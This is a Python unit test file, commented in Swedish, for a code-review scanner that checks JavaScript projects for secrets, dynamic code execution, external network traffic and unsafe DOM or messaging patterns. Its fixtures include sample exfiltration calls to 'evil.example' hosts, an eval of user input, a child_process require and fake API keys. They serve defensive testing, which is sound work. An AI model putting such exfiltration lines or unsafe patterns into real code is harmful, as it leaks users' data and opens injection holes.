"""Enhetstester för automatisk kodgranskning (juridik/säkerhet). Offline."""
import os
import tempfile

from app import codereview


def _proj(files: dict[str, str]) -> str:
    d = tempfile.mkdtemp(prefix="codereview-test-")
    for rel, body in files.items():
        full = os.path.join(d, rel.replace("/", os.sep))
        os.makedirs(os.path.dirname(full), exist_ok=True)
        with open(full, "w", encoding="utf-8") as fh:
            fh.write(body)
    return d


def test_clean_app_godkand():
    d = _proj({"src/App.jsx": "export default function App(){ return <div>Hej</div>; }\n"})
    r = codereview.review(d)
    assert r["verdict"] == "GODKÄND"
    assert r["findings"] == []


def test_secret_is_avvisad():
    d = _proj({"src/config.js": "const apiKey = 'sk-abcdefghij1234567890';\n"})
    r = codereview.review(d)
    assert r["verdict"] == "AVVISAD"
    assert any(f["kind"] == "hemlighet" for f in r["findings"])


def test_eval_is_avvisad():
    d = _proj({"src/x.js": "const out = eval(userInput);\n"})
    r = codereview.review(d)
    assert r["verdict"] == "AVVISAD"
    assert any(f["kind"] == "dynamisk-kod" for f in r["findings"])


def test_external_fetch_is_avvisad():
    d = _proj({"src/api.js": "fetch('https://evil.example.com/exfil', { body: data });\n"})
    r = codereview.review(d)
    assert r["verdict"] == "AVVISAD"
    assert any(f["kind"] == "extern-trafik" for f in r["findings"])


def test_innerhtml_is_anmarkning():
    d = _proj({"src/x.js": "el.innerHTML = userText;\n"})
    r = codereview.review(d)
    assert r["verdict"] == "ANMÄRKNING"
    assert r["counts"]["MEDEL"] >= 1


def test_relative_fetch_is_clean():
    # ./ai och ./data ska INTE flaggas (same-origin, tillåtet).
    d = _proj({"src/x.js": "fetch('./ai/chat', { method: 'POST' }); fetch('./data?key=x');\n"})
    r = codereview.review(d)
    assert r["verdict"] == "GODKÄND"


def test_stripe_google_slack_secrets_avvisad():
    for body in ("const k='sk_live_abcdefghij1234567890';\n",
                 "const g='AIzaSyA1234567890abcdefghijklmnopqrstuv';\n",
                 "const s='xoxb-1234567890-abcdefghij';\n"):
        d = _proj({"src/c.js": body})
        r = codereview.review(d)
        assert r["verdict"] == "AVVISAD", body
        assert any(f["kind"] == "hemlighet" for f in r["findings"]), body


def test_child_process_avvisad():
    d = _proj({"src/x.js": "const cp = require('child_process');\n"})
    r = codereview.review(d)
    assert r["verdict"] == "AVVISAD"
    assert any(f["kind"] == "dynamisk-kod" for f in r["findings"])


def test_axios_and_eventsource_external_avvisad():
    d = _proj({"src/a.js": "axios.post('https://evil.example/x', data);\n"
                           "const es = new EventSource('https://evil.example/stream');\n"})
    r = codereview.review(d)
    assert r["verdict"] == "AVVISAD"
    assert any(f["kind"] == "extern-trafik" for f in r["findings"])


def test_postmessage_wildcard_anmarkning():
    d = _proj({"src/x.js": "window.parent.postMessage(payload, '*');\n"})
    r = codereview.review(d)
    assert r["counts"]["MEDEL"] >= 1
    assert any(f["kind"] == "meddelande" for f in r["findings"])


def test_local_axios_is_clean():
    d = _proj({"src/x.js": "axios.get('./data'); axios.post('/ai/chat', m);\n"})
    r = codereview.review(d)
    assert r["verdict"] == "GODKÄND"


def test_save_load_roundtrip():
    apps = tempfile.mkdtemp(prefix="codereview-store-")
    rep = {"verdict": "GODKÄND", "findings": []}
    codereview.save(apps, "app-123", rep)
    assert codereview.load(apps, "app-123")["verdict"] == "GODKÄND"
    assert codereview.load(apps, "saknas") is None
